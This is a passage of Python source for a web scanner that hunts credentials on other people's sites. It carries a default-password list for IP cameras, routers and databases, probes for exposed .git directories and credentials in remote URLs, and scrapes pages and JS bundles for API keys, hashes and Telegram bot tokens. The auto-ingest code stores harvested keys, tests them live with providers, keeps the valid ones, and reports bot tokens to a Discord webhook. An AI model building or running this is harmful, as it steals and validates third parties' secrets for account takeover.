                    '.json', '.xml', '.yml', '.yaml'],
    'git_exposure': ['.git', '.gitignore', '.gitconfig', '.gitmodules']
}

# ============================================================================
# GIT EXPOSURE DETECTION - Paths to check for exposed .git directories
# ============================================================================
GIT_EXPOSURE_PATHS = [
    '/.git/HEAD',
    '/.git/config',
    '/.git/index',
    '/.git/logs/HEAD',
    '/.git/refs/heads/master',
    '/.git/refs/heads/main',
    '/.git/description',
    '/.git/COMMIT_EDITMSG',
    '/.git/packed-refs',
    '/.git/objects/info/packs',
]

# Files that might contain sensitive info in .git
GIT_SENSITIVE_FILES = [
    '/.git/config',              # May contain credentials
    '/.git/logs/HEAD',           # Commit history
    '/.git/COMMIT_EDITMSG',      # Last commit message
]

# Common default credentials for various systems
DEFAULT_CREDENTIALS = [
    # Generic defaults
    {'username': 'admin', 'password': 'admin', 'description': 'Generic admin'},
    {'username': 'admin', 'password': 'password', 'description': 'Generic admin'},
    {'username': 'admin', 'password': '1234', 'description': 'Generic admin'},
    {'username': 'admin', 'password': '12345', 'description': 'Generic admin'},
    {'username': 'admin', 'password': '', 'description': 'Generic admin (no password)'},
    {'username': 'administrator', 'password': 'administrator', 'description': 'Generic administrator'},
    {'username': 'root', 'password': 'root', 'description': 'Generic root'},
    {'username': 'root', 'password': 'admin', 'description': 'Generic root'},
    {'username': 'user', 'password': 'user', 'description': 'Generic user'},

    # IP Cameras
    {'username': 'admin', 'password': '888888', 'description': 'IP Camera'},
    {'username': 'admin', 'password': '123456', 'description': 'IP Camera'},
    {'username': 'admin', 'password': '4321', 'description': 'IP Camera'},
    {'username': 'admin', 'password': '1111', 'description': 'IP Camera'},
    {'username': 'admin', 'password': '00000000', 'description': 'Hikvision'},
    {'username': 'admin', 'password': '12345', 'description': 'Dahua/Hikvision'},
    {'username': 'admin', 'password': 'admin123', 'description': 'Foscam'},
    {'username': 'admin', 'password': '', 'description': 'Foscam (no password)'},
    {'username': 'root', 'password': 'pass', 'description': 'IP Camera'},
    {'username': 'root', 'password': '12345', 'description': 'IP Camera'},
    {'username': 'supervisor', 'password': 'supervisor', 'description': 'IP Camera'},
    {'username': 'ubnt', 'password': 'ubnt', 'description': 'Ubiquiti'},

    # Routers and Network Devices
    {'username': 'admin', 'password': 'admin', 'description': 'Router'},
    {'username': 'admin', 'password': 'password', 'description': 'Router'},
    {'username': 'admin', 'password': '1234', 'description': 'TP-Link'},
    {'username': 'admin', 'password': '', 'description': 'D-Link (no password)'},
    {'username': 'root', 'password': 'root', 'description': 'Router'},
    {'username': 'admin', 'password': 'smcadmin', 'description': 'SMC Router'},

    # CMS and Web Applications
    {'username': 'admin', 'password': 'admin', 'description': 'WordPress/Joomla'},
    {'username': 'admin', 'password': 'admin123', 'description': 'Generic CMS'},
    {'username': 'administrator', 'password': 'administrator', 'description': 'Generic CMS'},
    {'username': 'admin', 'password': 'changeme', 'description': 'Default changeme'},

    # Database defaults
    {'username': 'root', 'password': '', 'description': 'MySQL (no password)'},
    {'username': 'root', 'password': 'root', 'description': 'MySQL'},
    {'username': 'admin', 'password': 'admin', 'description': 'phpMyAdmin'},
    {'username': 'sa', 'password': '', 'description': 'MSSQL (no password)'},

    # DVR/NVR Systems
    {'username': 'admin', 'password': '1234', 'description': 'DVR/NVR'},
    {'username': 'admin', 'password': '12345', 'description': 'DVR/NVR'},
    {'username': 'admin', 'password': '123456', 'description': 'DVR/NVR'},
    {'username': 'admin', 'password': 'admin', 'description': 'DVR/NVR'},
    {'username': '666666', 'password': '666666', 'description': 'DVR'},
    {'username': '888888', 'password': '888888', 'description': 'DVR'},

    # IoT Devices
    {'username': 'admin', 'password': 'admin', 'description': 'IoT Device'},
    {'username': 'pi', 'password': 'raspberry', 'description': 'Raspberry Pi'},
    {'username': 'root', 'password': 'toor', 'description': 'IoT Device'},
]

def parse_version(version_str: str) -> Optional[tuple]:
    """Parse version string into tuple for comparison (uses pre-compiled pattern)"""
    try:
        match = COMPILED_VERSION_PATTERN.search(version_str)
        if match:
            version = match.group(1)
            return tuple(map(int, version.split('.')))
        return None
    except:
        return None

def check_vulnerabilities(server_header: str) -> List[Dict[str, str]]:
    """Check server version against expanded CVE database"""
    if not server_header:
        return []

    server_lower = server_header.lower()
    vulnerabilities = []

    # Detect server type from header - expanded to include more server types
    server_type = None
    if 'apache' in server_lower:
        server_type = 'apache'
    elif 'nginx' in server_lower:
        server_type = 'nginx'
    elif 'iis' in server_lower or 'microsoft' in server_lower:
        server_type = 'iis'
    elif 'lighttpd' in server_lower:
        server_type = 'lighttpd'
    elif 'tomcat' in server_lower:
        server_type = 'tomcat'
    elif 'jetty' in server_lower:
        server_type = 'jetty'
    elif 'openresty' in server_lower:
        server_type = 'openresty'
    elif 'haproxy' in server_lower:
        server_type = 'haproxy'
    elif 'php' in server_lower:
        server_type = 'php'
    elif 'weblogic' in server_lower:
        server_type = 'weblogic'
    elif 'jboss' in server_lower or 'wildfly' in server_lower:
        server_type = 'jboss'
    elif 'coldfusion' in server_lower:
        server_type = 'coldfusion'

    if not server_type or server_type not in CRITICAL_VULNS:
        return []

    server_version = parse_version(server_header)
    if not server_version:
        return []

    for vuln in CRITICAL_VULNS[server_type]:
        vulnerable = False

        if 'version_range' in vuln:
            min_ver = parse_version(vuln['version_range'][0])
            max_ver = parse_version(vuln['version_range'][1])
            if min_ver and max_ver and min_ver <= server_version <= max_ver:
                vulnerable = True

        elif 'version' in vuln:
            exact_ver = parse_version(vuln['version'])
            if exact_ver and server_version == exact_ver:
                vulnerable = True

        if vulnerable:
            vulnerabilities.append({
                'cve': vuln['cve'],
                'severity': vuln['severity'],
                'description': vuln['description'],
                'server': server_header
            })

    return vulnerabilities

def _add_secret_finding(findings, seen, ftype, value, severity, source_url):
    """Append a deduplicated finding. Stores the FULL value for downstream
    validation/ingestion and a truncated `value` for display/transport.

    The previous implementation truncated `value` in place, and auto-ingest then
    skipped anything containing '...', so every key longer than 50 chars (most
    modern tokens) was silently dropped before it could be validated.
    """
    if not value:
        return
    key = (ftype, value)
    if key in seen:
        return
    seen.add(key)
    display = value if len(value) <= 60 else value[:57] + '...'
    findings.append({
        'type': ftype,
        'value': display,
        'full_value': value,
        'severity': severity,
        'source_url': source_url,
    })


def scan_text_for_secrets(content: str, source_url: str, filename: str = '') -> List[Dict[str, Any]]:
    """Extract secret findings from a blob of text (file body, inline HTML, or a
    JS bundle). Pure function over `content` so it can be reused by file scanning
    and live page/JS scanning alike. Returns a deduplicated findings list."""
    findings: List[Dict[str, Any]] = []
    seen = set()
    filename_lower = filename.lower()

    # Telegram Bot Token
    for match in COMPILED_TELEGRAM_PATTERN.findall(content):
        _add_secret_finding(findings, seen, 'telegram_bot_token', match, 'CRITICAL', source_url)

    # AWS Secret Key (context-anchored)
    for match in COMPILED_AWS_SECRET_PATTERN.findall(content):
        _add_secret_finding(findings, seen, 'aws_secret_key', match[1], 'CRITICAL', source_url)

    # Patterns only meaningful in clearly sensitive contexts (avoid reporting
    # JWT/bearer/basic-auth found in arbitrary JS/HTML).
    sensitive_context_only = {'jwt_token', 'basic_auth', 'bearer_token'}
    sensitive_filename_indicators = [
        '.env', 'config', 'secret', 'credential', 'password', 'passwd',
        'token', 'auth', 'key', '.htpasswd', 'shadow'
    ]
    is_sensitive_file = any(ind in filename_lower for ind in sensitive_filename_indicators)

    for key_type, compiled_pattern in COMPILED_API_PATTERNS.items():
        if key_type in sensitive_context_only and not is_sensitive_file:
            continue
        # Use finditer + group(0) so patterns that contain a capturing group
        # (e.g. stripe sk_(live|test)_…, github (ghu|ghs)_…) yield the FULL key
        # rather than just the group — otherwise the stored/validated value is
        # mangled (e.g. 'live') and live validation always fails.
        for m in compiled_pattern.finditer(content):
            value = m.group(0)
            if key_type == 'jwt_token' and len(value) < 50:
                continue
            if key_type == 'facebook_access_token' and len(value) < 50:
                continue
            severity = 'CRITICAL' if 'private_key' in key_type or 'secret' in key_type else 'HIGH'
            _add_secret_finding(findings, seen, key_type, value, severity, source_url)

    # Database connection strings
    for compiled_pattern in COMPILED_DB_PATTERNS:
        for match in compiled_pattern.findall(content):
            _add_secret_finding(findings, seen, 'database_connection_string', match, 'HIGH', source_url)

    # Email addresses (aggregate; only noteworthy in bulk)
    emails = COMPILED_EMAIL_PATTERN.findall(content)
    if len(emails) > 5:
        findings.append({
            'type': 'email_addresses',
            'value': f'{len(emails)} email addresses found',
            'full_value': '',
            'severity': 'LOW',
            'source_url': source_url,
        })

    # Structured password hashes
    for hash_type, compiled_pattern in COMPILED_HASH_PATTERNS.items():
        matches = compiled_pattern.findall(content)
        if matches:
            for match in list(dict.fromkeys(matches))[:10]:
                value = match[0] if isinstance(match, tuple) else match
                _add_secret_finding(findings, seen, hash_type, value, 'HIGH', source_url)

    # Standalone raw hashes - require nearby password/hash context to cut FPs
    for ctx_match in list(COMPILED_STANDALONE_HASH_CONTEXT.finditer(content))[:20]:
        search_area = content[ctx_match.end():ctx_match.end() + 100]
        for match in COMPILED_MD5_PATTERN.findall(search_area)[:2]:
            _add_secret_finding(findings, seen, 'md5_hash', match, 'HIGH', source_url)
        for match in COMPILED_SHA1_PATTERN.findall(search_area)[:2]:
            _add_secret_finding(findings, seen, 'sha1_hash', match, 'HIGH', source_url)
        for match in COMPILED_SHA256_PATTERN.findall(search_area)[:2]:
            _add_secret_finding(findings, seen, 'sha256_hash', match, 'HIGH', source_url)

    return findings


# Sensitive env/config key names worth capturing even when the VALUE has no
# vendor prefix (e.g. DB_PASSWORD, APP_KEY, MAIL_PASSWORD). Used for explicit
# single-file/.env scans where generic KEY=VALUE credentials are expected.
_ENV_SECRET_KEY = re.compile(
    r'(?im)^[ \t]*(?:export[ \t]+)?'
    r'([A-Za-z0-9_.]*?'
    r'(?:PASSWORD|PASSWD|SECRET|TOKEN|API[_-]?KEY|APIKEY|ACCESS[_-]?KEY|'
    r'PRIVATE[_-]?KEY|CLIENT[_-]?SECRET|CREDENTIALS?|DATABASE_URL|DB_URL|DSN|'
    r'AUTH[_-]?KEY|ENCRYPTION[_-]?KEY|APP[_-]?KEY|SECRET[_-]?KEY))'
    r'[ \t]*[:=][ \t]*'
    r'(?:"([^"\n\r]+)"|\'([^\'\n\r]+)\'|([^\n\r#]+?))[ \t]*(?:#.*)?$'
)

# Obvious placeholders that are not real credentials.
_ENV_PLACEHOLDERS = {
    '', 'null', 'none', 'changeme', 'change_me', 'password', 'secret', 'xxx',
    'xxxx', 'todo', 'example', 'your_password_here', 'your-password', 'test',
    'true', 'false', '1', '0', 'root', 'admin', 'placeholder',
}


def extract_credential_pairs(content: str, source_url: str) -> List[Dict[str, Any]]:
    """Extract sensitive KEY=VALUE / KEY: VALUE credential assignments from env /
    config style text. Complements scan_text_for_secrets (which only matches
    vendor-prefixed secrets) so generic creds like DB_PASSWORD are still caught
    on deliberate single-file/.env scans."""
    findings: List[Dict[str, Any]] = []
    seen = set()
    for m in _ENV_SECRET_KEY.finditer(content):
        key = m.group(1)
        value = (m.group(2) or m.group(3) or m.group(4) or '').strip()
        # Strip surrounding quotes/whitespace, ignore placeholders & junk.
        value = value.strip().strip('"\'').strip()
        if len(value) < 4 or value.lower() in _ENV_PLACEHOLDERS:
            continue
        if value.startswith(('${', '{{', '<', '%')):  # template/interpolation
            continue
        dedup_key = (key.lower(), value)
        if dedup_key in seen:
            continue
        seen.add(dedup_key)
        display = f'{key}={value}' if len(value) <= 48 else f'{key}={value[:45]}...'
        findings.append({
            'type': 'env_credential',
            'key': key,
            'value': display,
            'full_value': value,
            'severity': 'HIGH',
            'source_url': source_url,
        })
    return findings


def scan_file_for_secrets(url: str, filename: str) -> Optional[Dict[str, Any]]:
    """Scan a file for sensitive information using PRE-COMPILED regex patterns for performance."""
    try:
        # Only scan text-based files
        text_extensions = ['.js', '.py', '.php', '.txt', '.log', '.conf', '.cfg',
                          '.json', '.xml', '.yml', '.yaml', '.env', '.config', '.ini',
                          '.properties', '.toml', '.sh', '.bash', '.zsh', '.bat', '.ps1',
                          '.vbs', '.sql', '.htpasswd', '.htaccess']

        if not any(filename.lower().endswith(ext) for ext in text_extensions):
            return None

        # Skip files that are unlikely to contain real secrets
        skip_files = [
            'package-lock.json', 'yarn.lock', 'pnpm-lock.yaml', 'composer.lock',
            'Gemfile.lock', 'Cargo.lock', 'poetry.lock', 'Pipfile.lock',
            'packages.lock.json', 'npm-shrinkwrap.json',
            '.min.js', '.bundle.js', 'vendor.js', 'vendors.js', 'chunk-vendors.js',
        ]

        # Skip documentation and license files - these generate many false positives
        skip_filenames_exact = [
            'license', 'license.txt', 'license.md', 'licence', 'licence.txt',
            'copying', 'copyright', 'authors', 'contributors',
            'readme', 'readme.txt', 'readme.md', 'readme.rst',
            'changelog', 'changelog.md', 'changelog.txt', 'changes',
            'history', 'history.md', 'contributing', 'contributing.md',
        ]

        filename_lower = filename.lower()
        if any(skip_file in filename_lower for skip_file in skip_files):
            return None

        # Check exact filename matches (strip path)
        basename = filename_lower.split('/')[-1]
        if basename in skip_filenames_exact:
            return None

        # Skip files in sample/demo/test paths
        url_lower = url.lower()
        skip_url_segments = [
            '/sample/', '/samples/', '/example/', '/examples/',
            '/demo/', '/demos/', '/test/', '/tests/', '/fixture/', '/fixtures/',
            '/mock/', '/mocks/', '/stub/', '/stubs/', '/doc/', '/docs/',
        ]
        if any(seg in url_lower for seg in skip_url_segments):
            return None

        # Skip large files to avoid memory issues
        response = requests.head(url, timeout=5, verify=False)
        content_length = response.headers.get('content-length')
        if content_length and int(content_length) > 1024 * 1024:  # Skip files > 1MB
            return None

        # Download and scan the file
        response = requests.get(url, timeout=10, verify=False)
        if response.status_code != 200:
            return None

        content = response.text
        findings = scan_text_for_secrets(content, url, filename)

        if findings:
            return {
                'filename': filename,
                'url': url,
                'findings': findings,
                'total_secrets': len(findings)
            }

        return None

    except Exception as e:
        return None


def check_git_exposure(base_url: str) -> Optional[Dict[str, Any]]:
    """
    Check for exposed .git directories which can leak source code and credentials.
    This is a CRITICAL vulnerability as it can expose entire repositories.
    """
    try:
        git_findings = {
            'exposed': False,
            'accessible_paths': [],
            'branch': None,
            'remote_url': None,
            'potential_secrets': [],
            'severity': 'CRITICAL',
            'description': 'Exposed .git directory - source code and credentials may be downloadable'
        }

        session = requests.Session()
        session.headers['User-Agent'] = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        session.verify = False

        # First, check if .git/HEAD exists (most reliable indicator)
        head_url = urljoin(base_url, '/.git/HEAD')
        try:
            response = session.get(head_url, timeout=5, allow_redirects=False)
            if response.status_code == 200:
                content = response.text.strip()
                # Valid .git/HEAD contains "ref: refs/heads/<branch>" or a commit hash
                if content.startswith('ref: refs/heads/') or (len(content) == 40 and all(c in '0123456789abcdef' for c in content)):
                    git_findings['exposed'] = True
                    git_findings['accessible_paths'].append('/.git/HEAD')

                    # Extract branch name
                    if content.startswith('ref: refs/heads/'):
                        git_findings['branch'] = content.replace('ref: refs/heads/', '')
                    else:
                        git_findings['branch'] = f'detached HEAD at {content[:8]}'

                    print(f"[GIT EXPOSURE] Found exposed .git at {base_url}")
                    print(f"               Branch: {git_findings['branch']}")
        except:
            pass

        # Content validators for each fallback path – must match real git file signatures
        _git_validators = {
            '/.git/config': lambda t: '[core]' in t and any(k in t for k in ('repositoryformatversion', 'filemode', 'bare', '[remote', '[branch')),
            '/.git/index': lambda t: t.encode('latin-1', errors='replace')[:4] == b'DIRC' if isinstance(t, str) else t[:4] == b'DIRC',
            '/.git/logs/HEAD': lambda t: bool(re.search(r'[0-9a-f]{40} [0-9a-f]{40}', t)),
            '/.git/refs/heads/master': lambda t: bool(re.fullmatch(r'[0-9a-f]{40}\s*', t.strip())),
            '/.git/refs/heads/main': lambda t: bool(re.fullmatch(r'[0-9a-f]{40}\s*', t.strip())),
            '/.git/description': lambda t: len(t) < 500 and ('repository' in t.lower() or 'unnamed' in t.lower() or len(t.strip()) > 0),
            '/.git/COMMIT_EDITMSG': lambda t: len(t) < 2000 and '\x00' not in t,
            '/.git/packed-refs': lambda t: '# pack-refs' in t or bool(re.search(r'[0-9a-f]{40} refs/', t)),
            '/.git/objects/info/packs': lambda t: t.strip().startswith('P pack-'),
        }

        # If HEAD wasn't accessible, try other paths with content validation
        if not git_findings['exposed']:
            for path in GIT_EXPOSURE_PATHS[1:5]:
                try:
                    test_url = urljoin(base_url, path)
                    response = session.get(test_url, timeout=3, allow_redirects=False)
                    if response.status_code != 200 or not response.content:
                        continue
                    validator = _git_validators.get(path)
                    if validator and not validator(response.text):
                        print(f"[GIT] {path} returned 200 but content doesn't look like a real git file – skipping")
                        continue
                    git_findings['exposed'] = True
                    git_findings['accessible_paths'].append(path)
                    print(f"[GIT EXPOSURE] Found accessible {path} at {base_url}")
                    break
                except:
                    continue

        # If .git is exposed, gather more information
        if git_findings['exposed']:
            # Check for config file (may contain remote URLs with credentials)
            config_url = urljoin(base_url, '/.git/config')
            try:
                response = session.get(config_url, timeout=5, allow_redirects=False)
                if response.status_code == 200 and '[core]' in response.text and any(
                    k in response.text for k in ('repositoryformatversion', 'filemode', 'bare', '[remote', '[branch')
                ):
                    config_content = response.text
                    git_findings['accessible_paths'].append('/.git/config')

                    # Extract remote URL
                    import re
                    remote_match = re.search(r'url\s*=\s*(.+)', config_content)
                    if remote_match:
                        remote_url = remote_match.group(1).strip()
                        git_findings['remote_url'] = remote_url
                        print(f"               Remote: {remote_url}")

                        # Check for embedded credentials in URL
                        if '@' in remote_url and '://' in remote_url:
                            # URL format: https://user:pass@host/repo
                            cred_match = re.search(r'://([^:]+):([^@]+)@', remote_url)
                            if cred_match:
                                git_findings['potential_secrets'].append({
                                    'type': 'git_credentials',
                                    'value': f"User: {cred_match.group(1)}, Pass: {cred_match.group(2)[:4]}***",
                                    'severity': 'CRITICAL'
                                })
                                print(f"               [CRITICAL] Credentials found in remote URL!")
            except:
                pass

            # Check for commit history
            logs_url = urljoin(base_url, '/.git/logs/HEAD')
            try:
                response = session.get(logs_url, timeout=5, allow_redirects=False)
                if response.status_code == 200:
                    git_findings['accessible_paths'].append('/.git/logs/HEAD')
                    # Count commits
                    commits = response.text.strip().split('\n')
                    git_findings['commit_count'] = len(commits)
                    print(f"               Commits accessible: ~{len(commits)}")
            except:
                pass

            # Check if index file is accessible (can be used to dump entire repo)
            index_url = urljoin(base_url, '/.git/index')
            try:
                response = session.get(index_url, timeout=5, allow_redirects=False)
                if response.status_code == 200 and len(response.content) > 12:
                    # Git index starts with "DIRC" magic bytes
                    if response.content[:4] == b'DIRC':
                        git_findings['accessible_paths'].append('/.git/index')
                        git_findings['index_accessible'] = True
                        print(f"               [CRITICAL] Git index accessible - full repo dump possible!")
            except:
                pass

            # Check for packed refs (branch/tag information)
            packed_refs_url = urljoin(base_url, '/.git/packed-refs')
            try:
                response = session.get(packed_refs_url, timeout=5, allow_redirects=False)
                if response.status_code == 200 and '# pack-refs' in response.text:
                    git_findings['accessible_paths'].append('/.git/packed-refs')
                    # Extract branch/tag names
                    refs = re.findall(r'refs/(heads|tags)/(\S+)', response.text)
                    git_findings['branches_tags'] = [f"{t}/{n}" for t, n in refs[:10]]
            except:
                pass

            return git_findings

        return None

    except Exception as e:
        print(f"[ERROR] Git exposure check failed for {base_url}: {e}")
        return None


async def async_check_git_exposure(session: aiohttp.ClientSession, base_url: str) -> Optional[Dict[str, Any]]:
    """
    Async version of git exposure check for better performance in async scanning.
    """
    try:
        git_findings = {
            'exposed': False,
            'accessible_paths': [],
            'branch': None,
            'remote_url': None,
            'potential_secrets': [],
            'severity': 'CRITICAL',
            'description': 'Exposed .git directory - source code and credentials may be downloadable'
        }

        # Check .git/HEAD first
        head_url = urljoin(base_url, '/.git/HEAD')
        try:
            async with session.get(head_url, timeout=aiohttp.ClientTimeout(total=5), allow_redirects=False) as response:
                if response.status == 200:
                    content = (await response.text()).strip()
                    if content.startswith('ref: refs/heads/') or (len(content) == 40 and all(c in '0123456789abcdef' for c in content)):
                        git_findings['exposed'] = True
                        git_findings['accessible_paths'].append('/.git/HEAD')
                        if content.startswith('ref: refs/heads/'):
                            git_findings['branch'] = content.replace('ref: refs/heads/', '')
                        print(f"[GIT EXPOSURE] Found exposed .git at {base_url}")
        except:
            pass

        if not git_findings['exposed']:
            return None

        # Check config for credentials
        config_url = urljoin(base_url, '/.git/config')
        try:
            async with session.get(config_url, timeout=aiohttp.ClientTimeout(total=5), allow_redirects=False) as response:
                if response.status == 200:
                    config_content = await response.text()
                    if '[core]' not in config_content and not any(
                        k in config_content for k in ('repositoryformatversion', 'filemode', 'bare', '[remote', '[branch')
                    ):
                        config_content = ''  # not a real git config
                    git_findings['accessible_paths'].append('/.git/config')

                    import re
                    remote_match = re.search(r'url\s*=\s*(.+)', config_content)
                    if remote_match:
                        remote_url = remote_match.group(1).strip()
                        git_findings['remote_url'] = remote_url

                        if '@' in remote_url and '://' in remote_url:
                            cred_match = re.search(r'://([^:]+):([^@]+)@', remote_url)
                            if cred_match:
                                git_findings['potential_secrets'].append({
                                    'type': 'git_credentials',
                                    'value': f"User: {cred_match.group(1)}",
                                    'severity': 'CRITICAL'
                                })
        except:
            pass

        # Check index
        index_url = urljoin(base_url, '/.git/index')
        try:
            async with session.get(index_url, timeout=aiohttp.ClientTimeout(total=5), allow_redirects=False) as response:
                if response.status == 200:
                    content = await response.read()
                    if len(content) > 12 and content[:4] == b'DIRC':
                        git_findings['accessible_paths'].append('/.git/index')
                        git_findings['index_accessible'] = True
        except:
            pass

        return git_findings

    except Exception as e:
        return None


# API key types that can be tested
TESTABLE_API_KEY_TYPES = {
    'openai_api_key': 'openai',
    'openai_project_key': 'openai',
    'anthropic_api_key': 'anthropic',
    'stripe_secret_key': 'stripe',
    'stripe_test_key': 'stripe',
    'stripe_live_key': 'stripe',
    'github_token': 'github',
    'github_oauth': 'github',
    'github_fine_grained': 'github',
    'huggingface_token': 'huggingface',
    'sendgrid_api': 'sendgrid',
    'gitlab_pat': 'gitlab',
    'gitlab_ci_token': 'gitlab',
    'groq_api_key': 'groq',
    'cloudflare_token': 'cloudflare',
    # Newly verifiable providers
    'slack_token': 'slack',
    'digitalocean_token': 'digitalocean',
    'npm_token': 'npm',
    'google_api': 'google',
}


def auto_ingest_api_keys(secrets: Dict[str, Any], source_url: str):
    """Automatically ingest found API keys, test them, and delete invalid ones"""
    if not secrets or not secrets.get('findings'):
        return

    for secret in secrets['findings']:
        secret_type = secret.get('type', '')
        secret_value = secret.get('full_value') or secret.get('value', '')

        # Skip if not a testable API key type
        if secret_type not in TESTABLE_API_KEY_TYPES:
            continue

        # Skip truncated values (contain '...')
        if '...' in secret_value:
            continue

        # Skip if value is too short (likely truncated or invalid)
        if len(secret_value) < 20:
            continue

        key_type = TESTABLE_API_KEY_TYPES[secret_type]
        print(f"[API KEY] Found {key_type} key, testing validity...")

        # Save to database first
        saved = db.save_api_key(
            key_type=key_type,
            key_value=secret_value,
            key_name=f"Auto-discovered {key_type}",
            source='scanner',
            found_at=source_url,
            notes=f"Automatically found during scan of {source_url}"
        )

        if not saved:
            print(f"[API KEY] Failed to save {key_type} key (may already exist)")
            continue

        # Get the key ID for testing
        keys = db.get_api_keys(key_type=key_type)
        key_id = None
        for k in keys:
            if k.get('key_value') == secret_value:
                key_id = k.get('id')
                break

        if not key_id:
            continue

        # Test the key
        try:
            test_result = api_key_tester.test_key(key_type, secret_value)

            if test_result.get('valid') is True:
                # Key is valid - update test result
                db.update_api_key_test_result(key_id, True, test_result)
                print(f"[API KEY] {key_type} key is VALID!")
            elif test_result.get('valid') is False:
                # Key is invalid - delete it
                db.delete_api_key(key_id)
                print(f"[API KEY] {key_type} key is INVALID, deleted from database")
            else:
                # Couldn't determine validity - keep but mark as untested
                db.update_api_key_test_result(key_id, None, test_result)
                print(f"[API KEY] {key_type} key validity unknown: {test_result.get('error')}")
        except Exception as e:
            print(f"[API KEY] Error testing {key_type} key: {e}")


# Hash types that should be auto-ingested (derived from HASH_METADATA).
INGESTABLE_HASH_TYPES = {
    k: v['name'] for k, v in HASH_METADATA.items() if v.get('ingest')
}


def auto_ingest_password_hashes(secrets: Dict[str, Any], source_url: str):
    """Automatically ingest found password hashes into the database"""
    if not secrets or not secrets.get('findings'):
        return

    for secret in secrets['findings']:
        secret_type = secret.get('type', '')
        secret_value = secret.get('full_value') or secret.get('value', '')

        # Skip if not a hash type we want to ingest
        if secret_type not in INGESTABLE_HASH_TYPES:
            continue

        # Skip truncated values (contain '...')
        if '...' in secret_value:
            continue

        # Skip if value is too short
        if len(secret_value) < 10:
            continue

        hash_type = secret_type
        hash_display = INGESTABLE_HASH_TYPES[secret_type]

        # Try to extract username if present in the source (e.g., from /etc/shadow format)
        username = None

        # Save to database
        saved = db.save_password_hash(
            hash_type=hash_type,
            hash_value=secret_value,
            username=username,
            source='scanner',
            found_at=source_url,
            notes=f"Auto-discovered {hash_display} hash during scan"
        )

        if saved:
            print(f"[HASH] Saved {hash_display} hash from {source_url}")
        # Note: If not saved, it likely already exists (duplicate)


def auto_ingest_telegram_tokens(secrets: Dict[str, Any], source_url: str):
    """Automatically ingest found Telegram bot tokens, validate them, and store"""
    if not secrets or not secrets.get('findings'):
        return

    for secret in secrets['findings']:
        secret_type = secret.get('type', '')
        secret_value = secret.get('full_value') or secret.get('value', '')

        # Only process telegram bot tokens
        if secret_type != 'telegram_bot_token':
            continue

        # Skip truncated values
        if '...' in secret_value:
            continue

        # Validate token format
        if not telegram_manager.validate_token_format(secret_value):
            print(f"[TELEGRAM] Invalid token format: {secret_value[:20]}...")
            continue

        print(f"[TELEGRAM] Testing token from {source_url}...")

        # Test if token is valid
        test_result = telegram_manager.test_token(secret_value)
        if not test_result.get('valid'):
            print(f"[TELEGRAM] Token invalid: {test_result.get('error', 'Unknown error')}")
            continue

        # Check capabilities
        capabilities = telegram_manager.check_capabilities(secret_value)

        # Save to database
        bot_info = test_result.get('bot_info', {})
        saved = db.save_telegram_token(secret_value, bot_info, capabilities)

        if saved:
            bot_username = bot_info.get('username', 'Unknown')
            print(f"[TELEGRAM] Saved valid token for @{bot_username} from {source_url}")

            # Send Discord notification about found bot
            if DISCORD_WEBHOOK_URL:
                try:
                    embed = {
                        "title": "Telegram Bot Token Found!",
                        "description": f"**Source:** [{source_url}]({source_url})",
                        "color": 5814783,  # Blue
                        "timestamp": datetime.utcnow().isoformat(),
                        "fields": [
                            {"name": "Bot Username", "value": f"@{bot_username}", "inline": True},
                            {"name": "Bot ID", "value": str(bot_info.get('id', 'N/A')), "inline": True},
                            {"name": "Can Read Messages", "value": str(capabilities.get('can_read_messages', False)), "inline": True},
                            {"name": "Can Get Updates", "value": str(capabilities.get('can_get_updates', False)), "inline": True},
                        ]
                    }
                    payload = {"username": "Deep Web Scanner", "embeds": [embed]}
                    requests.post(DISCORD_WEBHOOK_URL, json=payload, timeout=5)
                except:
                    pass


def ingest_secret_findings(secrets: Dict[str, Any], source_url: str) -> Dict[str, int]:
    """Run all auto-ingest pipelines (API keys, password hashes, telegram tokens)
    for a secrets bundle. Centralizes what used to be three separate calls so
    inline/JS/git findings get the same treatment as directory-listing files.

    Returns a summary count of how many testable items were handed to each
    pipeline (validation results land in the respective DB tables)."""
    summary = {'api_keys': 0, 'hashes': 0, 'telegram': 0}
    if not secrets or not secrets.get('findings'):
        return summary
    findings = secrets['findings']
    summary['api_keys'] = sum(1 for f in findings if f.get('type') in TESTABLE_API_KEY_TYPES)
    summary['hashes'] = sum(1 for f in findings if f.get('type') in INGESTABLE_HASH_TYPES)
    summary['telegram'] = sum(1 for f in findings if f.get('type') == 'telegram_bot_token')
    auto_ingest_api_keys(secrets, source_url)
    auto_ingest_password_hashes(secrets, source_url)
    auto_ingest_telegram_tokens(secrets, source_url)
    return summary


async def scan_page_and_assets(session: aiohttp.ClientSession, base_url: str,
                               content: str, soup: BeautifulSoup,
                               max_scripts: int = 8) -> List[Dict[str, Any]]:
    """Scan a live page's inline HTML and its linked same-origin JS bundles for
    secrets. This is where credentials most often leak on normal (non directory
    listing) sites, so it runs on every discovered page. Returns deduplicated
    findings across the HTML and all scanned scripts."""
    findings: List[Dict[str, Any]] = []
    seen = set()

    def _merge(new_findings):
        for f in new_findings:
            key = (f['type'], f.get('full_value') or f.get('value'))
            if key in seen:
                continue
            seen.add(key)
            findings.append(f)

    # Inline HTML (and any inline <script> content lives in here too).
    _merge(scan_text_for_secrets(content, base_url, filename='index.html'))

    # Linked same-origin .js bundles.
    base_host = urlparse(base_url).netloc
    script_urls = []
    for script in soup.find_all('script', src=True):
        src = script.get('src')
        if not src:
            continue
        full = urljoin(base_url, src)
        if urlparse(full).netloc != base_host:  # same-origin only (avoid CDN noise)
            continue
        if not full.lower().split('?')[0].endswith('.js'):
            continue
        script_urls.append(full)
        if len(script_urls) >= max_scripts:
            break

    for js_url in script_urls:
        try:
            async with session.get(js_url, timeout=aiohttp.ClientTimeout(total=10), ssl=False) as r:
                if r.status != 200:
                    continue
                cl = r.headers.get('content-length')
                if cl and int(cl) > 2 * 1024 * 1024:  # skip > 2MB bundles
                    continue
                js = await r.text()
                _merge(scan_text_for_secrets(js, js_url, filename=js_url.split('/')[-1].split('?')[0]))
        except Exception:
            continue

    return findings


# ============================================================================
# TECH FINGERPRINTING - lightweight Wappalyzer-style stack detection from
# response headers + body markers. Not exhaustive, but flags the high-signal
# frameworks/servers that drive follow-up probes and CVE matching.
# ============================================================================
FINGERPRINT_HEADER_SIGNATURES = {
    'x-powered-by': None,         # report raw value (PHP, Express, ASP.NET, ...)
    'x-aspnet-version': 'ASP.NET',
    'x-aspnetmvc-version': 'ASP.NET MVC',
    'x-generator': None,
    'x-drupal-cache': 'Drupal',
    'x-magento-cache-debug': 'Magento',
